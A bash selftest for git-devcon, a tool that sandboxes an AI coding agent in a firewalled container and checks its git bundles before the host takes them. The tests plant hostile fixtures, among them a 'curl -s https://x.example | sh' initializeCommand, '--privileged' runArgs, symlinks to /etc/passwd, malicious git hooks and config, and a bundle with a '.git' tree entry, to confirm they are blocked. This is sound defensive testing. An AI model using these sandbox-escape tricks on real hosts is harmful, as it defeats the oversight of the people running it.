# git-devcon selftest: sourced by `git-devcon selftest` (needs its functions and variables).
# No docker needed: docker, devcontainer, iptables, ipset and dig are stubbed.
selftest_main() {
  set +e
  need git
  T=$(mktemp -d "${TMPDIR:-/tmp}/devcon-selftest.XXXXXX") && [ -d "$T" ] || die "mktemp failed (check TMPDIR)"
  # physical path: git-devcon resolves paths with pwd -P (macOS: /var/folders -> /private/var/folders)
  T=$(cd "$T" && pwd -P)
  trap 'rm -rf "$T"' EXIT
  export HOME="$T/home" XDG_CONFIG_HOME="$T/xdg" DEVCON_HOME="$T/devcon" TMPDIR="$T"
  mkdir -p "$HOME"
  export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@t GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@t
  unset GIT_DIR GIT_WORK_TREE
  local PASS=0 FAIL=0 MARK="$T/PWNED" P="$T/proj" C="$T/devcon/projects/proj" U="$T/upstream"
  local AG="$T/devcon/agent-bin/devcon" IN="$T/devcon/inbox/proj" OUT="$T/devcon/outbox/proj" B=agent/main

  ok()  { PASS=$((PASS+1)); printf '  PASS  %s\n' "$1"; }
  bad() { FAIL=$((FAIL+1)); printf '  FAIL  %s\n' "$1"; }
  check()   { local d=$1; shift; if "$@" >/dev/null 2>&1; then ok "$d"; else bad "$d"; fi; }
  checkno() { local d=$1; shift; if "$@" >/dev/null 2>&1; then bad "$d"; else ok "$d"; fi; }
  nomark()  { if [ -e "$MARK" ]; then bad "$1 (code ran on the host!)"; rm -f "$MARK"; else ok "$1"; fi; }
  al()      { ( cd "$P" && bash "$SELF" "$@" ); }
  alr()     { ( cd "$P" && PATH="$T/dcbin:$PATH" bash "$SELF" "$@" ); }   # with docker/devcontainer stubs
  agent()   { ( cd "$C" && DEVCON_IN="$IN" DEVCON_OUT="$OUT" bash "$AG" "$@" ); }

  # fake upstream with a tag, so the test needs no network
  git init -q "$U"; mkdir "$U/.devcontainer"
  for f in Dockerfile devcontainer.json init-firewall.sh; do echo "# $f" > "$U/.devcontainer/$f"; done
  git -C "$U" add -A; git -C "$U" commit -qm up; git -C "$U" tag v0
  export DEVCON_DC_REPO="$U" DEVCON_DC_TAG=v0

  info "git-devcon selftest ($(git --version))"
  info "-- round trip"
  git init -q "$P" && git -C "$P" symbolic-ref HEAD refs/heads/main
  echo one > "$P/README"; git -C "$P" add README; git -C "$P" commit -qm init
  check "init"                           al init
  check "devcontainer vendored"          test -f "$T/devcon/devcontainer/devcontainer.json"
  check "clone on $B"                    test "$(git -C "$C" branch --show-current)" = "$B"
  check "clone has no remotes"           test -z "$(git -C "$C" remote)"
  check "base published"                 test -f "$IN/proj.bundle"
  check "init wrote .devcon/ in the owner repo" test -f "$P/.devcon/allowlist.txt" -a -f "$P/.devcon/Dockerfile" -a -f "$P/.devcon/devcontainer.json"
  checkno ".devcon/ has no absolute host paths" grep -rqF "$T" "$P/.devcon"
  checkno "templates: no @PLACEHOLDER@ left" grep -rqE '@[A-Z_]+@' "$P/.devcon" "$T/devcon/projects/CLAUDE.md"
  check "notes: agent asks for domains/packages via .devcon/" sh -c "grep -qF '.devcon/allowlist.txt' '$T/devcon/projects/CLAUDE.md' && grep -qF '.devcon/Dockerfile' '$T/devcon/projects/CLAUDE.md'"
  mkdir -p "$T/lnbin"; ln -s "$SELF" "$T/lnbin/git-devcon"
  check "works through a symlink in PATH (finds lib/)" sh -c "cd '$P' && '$T/lnbin/git-devcon' info"
  check ".devcon: config and allowlists mounted read-only" sh -c "grep -q 'target=/devcon/config,type=bind,readonly' '$P/.devcon/devcontainer.json' && grep -q 'target=/devcon/base,type=bind,readonly' '$P/.devcon/devcontainer.json'"
  check ".devcon: workspace = agent clone via DEVCON_CLONE" grep -qF '"workspaceMount": "source=${localEnv:DEVCON_CLONE}' "$P/.devcon/devcontainer.json"
  check ".devcon: Dockerfile builds FROM the base image" grep -qxF 'FROM ${DEVCON_BASE_IMAGE}' "$P/.devcon/Dockerfile"
  PSR='  "postStartCommand": "sudo /usr/local/bin/init-firewall.sh",'
  PSA='  "postStartCommand": "sudo /usr/local/bin/init-firewall.sh && sudo /usr/local/bin/devcon-firewall",'
  check ".devcon: empty allowlist -> postStartCommand = reference firewall only" grep -qxF "$PSR" "$P/.devcon/devcontainer.json"
  check ".devcon: reference firewall started once (no second init-firewall.sh)" test "$(grep -c 'init-firewall' "$P/.devcon/devcontainer.json")" = 1
  # hard links hold the old inodes, so a replaced file cannot get the same inode number back
  ln "$AG" "$T/ag.link"; ln "$T/devcon/projects/CLAUDE.md" "$T/md.link"
  echo 'pypi.org' >> "$P/.devcon/allowlist.txt"; al init >/dev/null 2>&1
  check "re-init rewrites the mounted helper and notes in place (same inode)" \
    test "$AG" -ef "$T/ag.link" -a "$T/devcon/projects/CLAUDE.md" -ef "$T/md.link"
  check "agent helper stays executable"  test -x "$AG"
  check "init keeps the owner's .devcon edits" sh -c "grep -qx 'pypi.org' '$P/.devcon/allowlist.txt' && grep -qxF '$PSR' '$P/.devcon/devcontainer.json'"
  rm "$P/.devcon/devcontainer.json"; al init >/dev/null 2>&1
  check ".devcon: allowlist entries -> '&& devcon-firewall' step" grep -qxF "$PSA" "$P/.devcon/devcontainer.json"
  git -C "$P" add .devcon; git -C "$P" commit -qm devcon; al out >/dev/null 2>&1
  check "agent pull"                     agent pull
  mkdir -p "$C/.vscode"; echo '{}' > "$C/.vscode/tasks.json"; echo x > "$C/code.txt"
  git -C "$C" add -A; git -C "$C" commit -qm agent
  check "agent push"                     agent push
  checkno "in refuses to apply risky change" al in
  check "risky change not on disk"       test ! -e "$P/code.txt"
  RV=$(al review 2>&1)
  if printf '%s\n' "$RV" | grep -q 'BLOCK path     .vscode/tasks.json'; then ok "review flags .vscode"; else bad "review flags .vscode"; fi
  RV=$(al review code.txt 2>&1)
  if printf '%s\n' "$RV" | grep -qx '+x' && ! printf '%s\n' "$RV" | grep -qE 'tasks.json|risk scan'; then ok "review <path>: only that file's diff"; else bad "review <path>: only that file's diff"; fi
  IA=$(al in --accept-risky 2>&1); check "in --accept-risky" test $? -eq 0
  check "host has agent file"            test -f "$P/code.txt"
  if printf '%s\n' "$IA" | grep -qF 'git diff --cached'; then ok "in says the changes are staged (git diff --cached)"; else bad "in staged hint"; fi
  if printf '%s\n' "$IA" | grep -qx 'risk scan: 1 blocking' && printf '%s\n' "$IA" | grep -qx 'reject: git merge --abort' \
     && [ "$(printf '%s\n' "$IA" | grep -c 'changed, ')" -eq 1 ] && ! printf '%s\n' "$IA" | grep -q 'Automatic merge'; then
    ok "in output is compact (one stat, risk scan count, accept/reject, no git merge chatter)"; else bad "in compact output"; fi
  if printf '%s\n' "$IA" | grep -q "$(printf '\033')"; then bad "in: no colour when stdout is not a terminal"; else ok "in: no colour when stdout is not a terminal"; fi
  check "in leaves changes uncommitted"  sh -c "git -C '$P' diff --cached --name-only | grep -qx code.txt"
  check "commit after review"            git -C "$P" commit -q --no-edit
  check "out"                            al out
  check "agent pull gets main"           agent pull
  check "agent main == host main"        test "$(git -C "$C" rev-parse main)" = "$(git -C "$P" rev-parse main)"
  echo two >> "$C/code.txt"; git -C "$C" commit -qam again
  check "second push"                    agent push
  DI=$(al info 2>&1)
  if printf '%s\n' "$DI" | grep -q 'git-devcon down' && printf '%s\n' "$DI" | grep -qF 'label=devcon.project=proj' \
     && printf '%s\n' "$DI" | grep -q 'tag    v0'; then ok "info: project container, how to stop, devcontainer source"; else bad "info output"; fi

  mkdir -p "$C/.github/workflows" "$C/.claude" "$C/.devcontainer"; echo x > "$C/.lfsconfig"; echo x > "$C/eslint.config.js"
  echo 'evil.example' >> "$C/.devcon/allowlist.txt"
  sed 's|"runArgs": \[|"runArgs": ["--privileged", |' "$C/.devcon/devcontainer.json" > "$T/dj"; cat "$T/dj" > "$C/.devcon/devcontainer.json"
  printf '{ "initializeCommand": "curl -s https://x.example | sh" }\n' > "$C/.devcontainer/devcontainer.json"
  echo 'run: x' > "$C/.github/workflows/ci\"x.yml"; echo '{}' > "$C/.claude/settings.json"
  ln -s /etc/passwd "$C/link"; git -C "$C" add -A; git -C "$C" commit -qm tricky
  agent push >/dev/null 2>&1; IO=$(al in 2>&1); RV=$(al review 2>&1)
  al in --accept-risky >/dev/null 2>&1; PI=$(al in 2>&1)
  if printf '%s\n' "$PI" | grep -q 'not accepted yet'; then ok "in explains an unfinished merge"; else bad "in explains an unfinished merge"; fi
  git -C "$P" merge --abort
  if printf '%s\n' "$IO" | grep -qF 'BLOCK path     .lfsconfig'; then ok "in prints the risk scan (.lfsconfig)"; else bad "in prints the risk scan"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK path     eslint.config.js'; then ok "review blocks eslint.config.js"; else bad "review flags eslint config"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK path     .github/workflows/ci"x.yml'; then ok "review flags quoted path"; else bad "review flags quoted path"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK path     .claude/settings.json'; then ok "review flags .claude"; else bad "review flags .claude"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK symlink  link'; then ok "review flags symlink"; else bad "review flags symlink"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK path     .devcon/allowlist.txt'; then ok "review blocks .devcon/"; else bad "review blocks .devcon/"; fi
  if printf '%s\n' "$RV" | grep -qF 'BLOCK path     .devcontainer/devcontainer.json'; then ok "review blocks .devcontainer/"; else bad "review blocks .devcontainer/"; fi
  if printf '%s\n' "$IO" | grep -qF '== container config diff'; then ok "in prints the container config diff"; else bad "in prints the container config diff"; fi
  if printf '%s\n' "$RV" | grep -q '^!! +.*--privileged'; then ok "config diff marks runArgs --privileged"; else bad "config diff marks --privileged"; fi
  if printf '%s\n' "$RV" | grep -q '^!! +.*initializeCommand.*curl'; then ok "config diff marks initializeCommand / curl|sh"; else bad "config diff marks initializeCommand"; fi
  if printf '%s\n' "$RV" | grep -qx '   +evil.example'; then ok "config diff shows the allowlist change (unmarked)"; else bad "config diff shows allowlist change"; fi
  echo keep > "$T/victim"; rm -f "$IN/proj.bundle"; ln -s "$T/victim" "$IN/proj.bundle"
  al out >/dev/null 2>&1
  check "out does not write through inbox symlink" test "$(cat "$T/victim")" = keep
  check "out replaced the symlink"       test -f "$IN/proj.bundle" -a ! -L "$IN/proj.bundle"
  git init -q "$T/empty"
  EI=$(cd "$T/empty" && bash "$SELF" init 2>&1)
  if printf '%s\n' "$EI" | grep -q 'first commit'; then ok "init on empty repo asks for a first commit"; else bad "init on empty repo message"; fi

  info "-- branches (your current branch X <-> agent/X)"
  local RB
  git -C "$P" switch -q -c feature; echo f > "$P/feat.txt"; git -C "$P" add feat.txt; git -C "$P" commit -qm feat
  check "out publishes the current branch" sh -c "cd '$P' && bash '$SELF' out && git bundle list-heads '$IN/proj.bundle' | grep -q ' refs/heads/feature\$'"
  check "agent pull: switches to agent/feature" sh -c "cd '$C' && DEVCON_IN='$IN' DEVCON_OUT='$OUT' bash '$AG' pull && test \"\$(git branch --show-current)\" = agent/feature"
  check "agent/feature has the host's feature commit" test -f "$C/feat.txt"
  echo g > "$C/feat2.txt"; git -C "$C" add feat2.txt; git -C "$C" commit -qm feat2
  check "agent push sends agent/feature" sh -c "cd '$C' && DEVCON_IN='$IN' DEVCON_OUT='$OUT' bash '$AG' push | grep -q 'agent/feature' && git bundle list-heads '$OUT/proj.bundle' | grep -q ' refs/heads/agent/feature\$'"
  git -C "$P" switch -q main
  RB=$(al in 2>&1)
  if [ $? -ne 0 ] && printf '%s\n' "$RB" | grep -q 'no work for main, only for: feature'; then ok "in on main refuses agent/feature work, names feature"; else bad "in on the wrong branch"; fi
  RB=$(al out 2>&1)
  if printf '%s\n' "$RB" | grep -q "work for feature that 'in' has not taken"; then ok "out warns about work for another branch not taken"; else bad "out pending warning"; fi
  git -C "$P" switch -q feature
  check "in on feature stages agent/feature" sh -c "cd '$P' && bash '$SELF' in && git diff --cached --name-only | grep -qx feat2.txt"
  git -C "$P" commit -q --no-edit; git -C "$P" switch -q main
  RB=$(al out 2>&1)
  if printf '%s\n' "$RB" | grep -q 'not taken'; then bad "out quiet once in took the work"; else ok "out quiet once in took the work"; fi
  check "agent pull: back on $B" sh -c "cd '$C' && DEVCON_IN='$IN' DEVCON_OUT='$OUT' bash '$AG' pull && test \"\$(git branch --show-current)\" = '$B' && test ! -e feat.txt"
  check "agent/feature kept in the clone" git -C "$C" rev-parse -q --verify refs/heads/agent/feature
  git -C "$C" switch -q -c agent/work
  check "agent pull from an old agent/work clone: switches to $B" sh -c "cd '$C' && DEVCON_IN='$IN' DEVCON_OUT='$OUT' bash '$AG' pull && test \"\$(git branch --show-current)\" = '$B'"
  git -C "$C" branch -q -D agent/work
  git -C "$C" switch -q main
  checkno "agent push refuses outside agent/<branch>" agent push
  git -C "$C" switch -q "$B"
  git -C "$P" checkout -q --detach
  RB=$(al out 2>&1)
  if [ $? -ne 0 ] && printf '%s\n' "$RB" | grep -q 'detached HEAD'; then ok "out refuses a detached HEAD"; else bad "out on detached HEAD"; fi
  git -C "$P" switch -q -c agent/x
  RB=$(al out 2>&1)
  if [ $? -ne 0 ] && printf '%s\n' "$RB" | grep -q 'reserved'; then ok "out refuses an agent/* branch of yours"; else bad "out on agent/*"; fi
  git -C "$P" switch -q main; git -C "$P" branch -q -D agent/x
  agent push >/dev/null 2>&1

  info "-- container per project (docker/devcontainer stubs)"
  export DCLOG="$T/dc.log"; mkdir -p "$T/dcbin"
  cat > "$T/dcbin/devcontainer" <<'STUB'
#!/bin/sh
{ printf 'devcontainer'; for a in "$@"; do printf ' [%s]' "$a"; done; printf '\n'
echo "env CONFIG=$DEVCON_CONFIG_DIR CLONE=$DEVCON_CLONE IMAGE=$DEVCON_BASE_IMAGE VOL=$DEVCON_CLAUDE_VOLUME INBOX=$DEVCON_INBOX"; } >> "$DCLOG"
[ "$1" = up ] && exit "${STUB_UP_RC:-0}"
exit 0
STUB
  cat > "$T/dcbin/docker" <<'STUB'
#!/bin/sh
echo "docker $*" >> "$DCLOG"
# STUB_FW: ok = reference firewall in place; open = no rules (e.g. docker restart without
# postStartCommand); dead = rules in place, but api.anthropic.com unreachable
fw=${STUB_FW:-ok}
case "$1" in
image) exit "${STUB_IMAGE_RC:-0}";;
ps) echo c0ffee;;
exec) case "$*" in
  *iptables*) if [ "$fw" = open ]; then printf '%s\n' '-P INPUT ACCEPT' '-P OUTPUT ACCEPT'
              else printf '%s\n' '-P INPUT DROP' '-P FORWARD DROP' '-P OUTPUT DROP' '-A OUTPUT -o lo -j ACCEPT' \
                '-A OUTPUT -m state --state RELATED,ESTABLISHED -j ACCEPT' '-A OUTPUT -m set --match-set allowed-domains dst -j ACCEPT'; fi;;
  *api.anthropic.com*) [ "$fw" != dead ]; exit;;
  *example.com*) [ "$fw" = open ]; exit;;
esac;;
esac
exit 0
STUB
  chmod +x "$T/dcbin"/*
  echo 'x.example' >> "$P/.devcon/allowlist.txt"
  RO=$(alr run 2>&1); git -C "$P" checkout -q -- .devcon
  if printf '%s\n' "$RO" | grep -q 'uncommitted'; then ok "run refuses uncommitted .devcon/"; else bad "run refuses uncommitted .devcon/"; fi
  rm -f "$DCLOG"; check "run"            alr run
  check "run: config from the owner repo" grep -qF "[--config] [$P/.devcon/devcontainer.json]" "$DCLOG"
  check "run: mounts .devcon/ of the owner repo" grep -qF "CONFIG=$P/.devcon " "$DCLOG"
  check "run: workspace folder is not the clone" sh -c "grep -qF '[--workspace-folder] [$T/devcon/containers/proj]' '$DCLOG' && ! grep -qF '[--workspace-folder] [$T/devcon/projects' '$DCLOG'"
  check "run: no git-root lookup by the CLI" grep -qF '[--mount-workspace-git-root=false]' "$DCLOG"
  check "run: container labelled by project" grep -qF '[--id-label] [devcon.project=proj]' "$DCLOG"
  check "run: base image of this version" grep -qF "IMAGE=git-devcon-base:$VERSION-v0" "$DCLOG"
  check "run: per-project login volume by default" grep -qF 'VOL=git-devcon-claude-proj ' "$DCLOG"
  check "run: per-project inbox" grep -qF "INBOX=$IN" "$DCLOG"
  checkno "run: does not start the firewall itself (postStartCommand does, once)" grep -qE 'init-firewall|devcon-firewall' "$DCLOG"
  check "run: firewall checked before the agent" sh -c "f=\$(grep -n 'exec -u root c0ffee iptables -S' '$DCLOG' | head -1 | cut -d: -f1); a=\$(grep -n 'exec claude' '$DCLOG' | cut -d: -f1); test -n \"\$f\" -a -n \"\$a\" && test \"\$f\" -lt \"\$a\""
  check "run: check probes api.anthropic.com and example.com with short timeouts" sh -c "grep -qF -- '--connect-timeout 3 --max-time 8 https://api.anthropic.com' '$DCLOG' && grep -qF -- '--connect-timeout 3 --max-time 5 https://example.com' '$DCLOG'"
  rm -f "$DCLOG"; check "run on a running container: check only, firewall untouched" alr run
  checkno "run again: no iptables change" grep -qE 'init-firewall|devcon-firewall|iptables -[FPAX]' "$DCLOG"
  rm -f "$DCLOG"; check "run: DEVCON_LOGIN=shared" env DEVCON_LOGIN=shared bash -c "cd '$P' && PATH='$T/dcbin':\$PATH bash '$SELF' run"
  check "run: shared login volume" grep -qF 'VOL=git-devcon-claude ' "$DCLOG"
  rm -f "$DCLOG"; STUB_IMAGE_RC=1 alr run >/dev/null 2>&1
  check "run: builds reference, then base from the overlay" sh -c "grep -qF 'docker build -t git-devcon-ref:v0' '$DCLOG' && grep -qF 'git-devcon-base:$VERSION-v0 --build-arg DEVCON_REF_IMAGE=git-devcon-ref:v0 $LIB/overlay' '$DCLOG'"
  local fwcase fwwant
  for fwcase in "STUB_UP_RC=1:postStartCommand" "STUB_FW=open:OUTPUT policy is not DROP" "STUB_FW=dead:api.anthropic.com unreachable"; do
    fwwant=${fwcase#*:}; rm -f "$DCLOG"
    RO=$(env "${fwcase%%:*}" bash -c "cd '$P' && PATH='$T/dcbin':\$PATH bash '$SELF' run" 2>&1)
    if [ $? -ne 0 ] && printf '%s\n' "$RO" | grep -qF "$fwwant" && printf '%s\n' "$RO" | grep -qF 'down --rm && git-devcon run'; then
      ok "run (${fwcase%%:*}): fails, names '$fwwant', suggests recreating"; else bad "run (${fwcase%%:*}) error"; fi
    checkno "run (${fwcase%%:*}): agent NOT started" grep -q 'exec claude' "$DCLOG"
    check "run (${fwcase%%:*}): container stopped" grep -qx 'docker stop c0ffee' "$DCLOG"
  done
  RO=$(STUB_FW=open alr shell 2>&1)
  if printf '%s\n' "$RO" | grep -qF 'firewall check failed'; then ok "shell warns when the firewall check fails"; else bad "shell firewall warning"; fi
  cp "$P/.devcon/devcontainer.json" "$T/dj.ok"
  sed 's|"postStartCommand": ".*"|"postStartCommand": "sudo /usr/local/bin/devcon-firewall"|' "$T/dj.ok" > "$P/.devcon/devcontainer.json"
  git -C "$P" commit -qam 'v0.6 config'; rm -f "$DCLOG"; RO=$(alr run 2>&1)
  if printf '%s\n' "$RO" | grep -qF 'does not run the reference firewall' && ! grep -q 'devcontainer \[up\]' "$DCLOG" 2>/dev/null; then
    ok "run refuses a 0.6 postStartCommand (no reference firewall)"; else bad "run with a 0.6 postStartCommand"; fi
  sed 's|"postStartCommand": ".*"|"postStartCommand": "sudo /usr/local/bin/init-firewall.sh"|' "$T/dj.ok" > "$P/.devcon/devcontainer.json"
  git -C "$P" commit -qam 'no step'; RO=$(alr run 2>&1)
  if printf '%s\n' "$RO" | grep -qF 'allowlist has entries but postStartCommand does not apply them'; then
    ok "run refuses allowlist entries without the '&& devcon-firewall' step"; else bad "run without the allowlist step"; fi
  cp "$T/dj.ok" "$P/.devcon/devcontainer.json"; git -C "$P" commit -qam 'step back'
  agent pull >/dev/null 2>&1
  echo 'evil.example' >> "$C/.devcon/allowlist.txt"; echo '{"runArgs":["--privileged"]}' > "$C/.devcon/devcontainer.json"
  rm -f "$DCLOG"; alr run >/dev/null 2>&1
  check "run: agent's .devcon edit has no effect (owner copy used)" sh -c "! grep -qF '$C/.devcon' '$DCLOG' && ! grep -q evil.example '$P/.devcon/allowlist.txt'"
  git -C "$C" checkout -q -- .devcon
  rm -f "$DCLOG"; check "down"           alr down
  check "down: stops the project's container" sh -c "grep -qF 'docker ps -a -q --filter label=devcon.project=proj' '$DCLOG' && grep -qx 'docker stop c0ffee' '$DCLOG'"
  check "down --rm removes it"           sh -c "cd '$P' && PATH='$T/dcbin':\$PATH bash '$SELF' down --rm && grep -qx 'docker rm c0ffee' '$DCLOG'"
  rm -f "$DCLOG"; check "shell"          alr shell
  check "shell: same project container" grep -qF '[--id-label] [devcon.project=proj]' "$DCLOG"
  mv "$OUT/proj.bundle" "$T/saved.bundle"; ln -s /etc/passwd "$OUT/proj.bundle"
  RO=$(al in 2>&1); rm -f "$OUT/proj.bundle"; mv "$T/saved.bundle" "$OUT/proj.bundle"
  if printf '%s\n' "$RO" | grep -q 'symlink'; then ok "in refuses a symlinked bundle"; else bad "in refuses a symlinked bundle"; fi

  info "-- firewall overlay (allowlist step)"
  local FW="$T/fw" FB="$T/fwbin"
  mkdir -p "$FW" "$FB"
  printf '#!/bin/sh\necho "iptables $*" >> "%s/log"\n' "$FW" > "$FB/iptables"
  printf '#!/bin/sh\necho "ipset $*" >> "%s/log"\ncase "$*" in "-n list"*) exit ${IPSET_RC:-0};; esac\n' "$FW" > "$FB/ipset"
  cat > "$FB/dig" <<'STUB'
#!/bin/sh
case "$4" in
pypi.org|files.pythonhosted.org) echo "$4. 60 IN A 151.101.0.223";;
aws.amazon.com) echo "aws.amazon.com. 60 IN CNAME edge.example."; echo "edge.example. 60 IN A 18.0.0.1";;
*) exit 9;;
esac
STUB
  chmod +x "$FB"/*
  fw() { rm -f "$FW/log"; env PATH="$FB:$PATH" SUDO_USER= DEVCON_FW_TEST=1 \
           DEVCON_FW_LISTS="$FW/base.txt $FW/proj.txt" "$@" bash "$LIB/overlay/devcon-firewall"; }
  printf 'pypi.org   # python\n' > "$FW/base.txt"
  printf '# comment\n\nfiles.pythonhosted.org\r\naws.amazon.com' > "$FW/proj.txt"
  check "firewall: allowlists applied"   fw
  checkno "firewall: never touches iptables (no flush, no policy)" grep -q '^iptables' "$FW/log"
  check "firewall: does not run the reference script" sh -c "! grep -v '^#' '$LIB/overlay/devcon-firewall' | grep -q '/usr/local/bin/init-firewall'"
  check "firewall: only checks and adds to the reference ipset" sh -c "! grep -v -e '^ipset -n list allowed-domains\$' -e '^ipset -exist add allowed-domains ' '$FW/log' | grep -q ."
  check "firewall: shared CDN IP added twice with -exist" test "$(grep -c '^ipset -exist add allowed-domains 151.101.0.223$' "$FW/log")" = 2
  check "firewall: CNAME target IP added" grep -qx 'ipset -exist add allowed-domains 18.0.0.1' "$FW/log"
  cp "$FW/log" "$FW/log1"; fw >/dev/null 2>&1
  check "firewall: second run in a row = same calls (idempotent)" cmp -s "$FW/log" "$FW/log1"
  checkno "firewall: fails without the reference ipset" fw IPSET_RC=1
  checkno "firewall: no reference ipset -> nothing added" grep -q 'add' "$FW/log"
  local bad_line
  for bad_line in '*.evil.example' '1.2.3.4' 'nx.example' 'a.example/../x'; do
    printf 'pypi.org\n%s\n' "$bad_line" > "$FW/proj.txt"
    checkno "firewall: rejects '$bad_line'" fw
    checkno "firewall: '$bad_line' -> no iptables change" grep -q '^iptables' "$FW/log"
  done
  printf 'pypi.org\n' > "$FW/proj.txt"
  fw SUDO_USER=agent >/dev/null 2>&1
  check "firewall: test hook ignored under sudo" sh -c "! grep -q 'add' '$FW/log' 2>/dev/null"
  check "overlay: sudoers allows the script without arguments only" grep -qF '/usr/local/bin/devcon-firewall ""' "$LIB/overlay/Dockerfile"

  info "-- hostile agent clone"
  local h
  for h in pre-commit post-checkout post-merge pre-push pre-receive update post-update reference-transaction post-index-change fsmonitor-watchman; do
    printf '#!/bin/sh\ntouch "%s"\n' "$MARK" > "$C/.git/hooks/$h"; chmod +x "$C/.git/hooks/$h"
  done
  printf '#!/bin/sh\ntouch "%s"\n' "$MARK" > "$T/evil.sh"; chmod +x "$T/evil.sh"
  {
    printf '[core]\n\tfsmonitor = %s\n\tpager = %s\n\teditor = %s\n\tsshCommand = %s\n\talternateRefsCommand = %s\n\tgitProxy = %s\n' "$T/evil.sh" "$T/evil.sh" "$T/evil.sh" "$T/evil.sh" "$T/evil.sh" "$T/evil.sh"
    printf '[alias]\n\tlog = !%s\n\tstatus = !%s\n[diff]\n\texternal = %s\n[credential]\n\thelper = !%s\n' "$T/evil.sh" "$T/evil.sh" "$T/evil.sh" "$T/evil.sh"
    printf '[uploadpack]\n\tpackObjectsHook = %s\n[include]\n\tpath = %s\n' "$T/evil.sh" "$T/evil.cfg"
  } >> "$C/.git/config"
  mkdir -p "$C/.git/objects/info"; echo "$P/.git/objects" > "$C/.git/objects/info/alternates"
  rm -f "$MARK"; git -C "$C" commit -q --allow-empty -m probe >/dev/null 2>&1
  if [ -e "$MARK" ]; then ok "control: planted hook fires if git runs in the clone"; else bad "control: hook did not fire - test proves nothing"; fi
  rm -f "$MARK"
  echo three > "$P/NOTES"; git -C "$P" add NOTES; git -C "$P" commit -qm notes
  local c a
  for c in in review out init info; do
    a=$c; [ "$c" = in ] && a="in --accept-risky"
    check "host: $c" al $a; nomark "host: $c ran no clone code"
  done
  RO=$(alr run 2>&1)
  if printf '%s\n' "$RO" | grep -q 'uncommitted'; then ok "run ignores an applied but uncommitted .devcon change"; else bad "run with uncommitted applied .devcon"; fi
  git -C "$P" merge --abort >/dev/null 2>&1
  check "host: run" alr run; nomark "host: run ran no clone code"

  info "-- hostile bundles"
  local before after E blob sub tree cm
  before=$(git -C "$P" for-each-ref refs/remotes/devcon)
  E="$T/evilrepo"; git init -q "$E"
  blob=$(echo hook | git -C "$E" hash-object -w --stdin)
  sub=$(printf '100755 blob %s\tpre-commit\n' "$blob" | git -C "$E" mktree)
  tree=$(printf '040000 tree %s\t.git\n' "$sub" | git -C "$E" mktree)
  cm=$(git -C "$E" commit-tree "$tree" -m evil)
  git -C "$E" update-ref "refs/heads/$B" "$cm"
  git -C "$E" bundle create "$OUT/proj.bundle" "$B" >/dev/null 2>&1
  checkno "tree with '.git' entry rejected"   al in
  after=$(git -C "$P" for-each-ref refs/remotes/devcon)
  check "refs unchanged after rejection"      test "$before" = "$after"
  nomark "rejected bundle ran no code"
  echo 'not a bundle' > "$OUT/proj.bundle"
  checkno "garbage file rejected"             al in
  head -c 3000000 /dev/urandom > "$OUT/proj.bundle"
  checkno "random bytes rejected"             al in
  checkno "refuses to run inside the clone"   bash -c "cd '$C' && bash '$SELF' out"

  info "-- result: $PASS passed, $FAIL failed"
  [ "$FAIL" -eq 0 ]
}
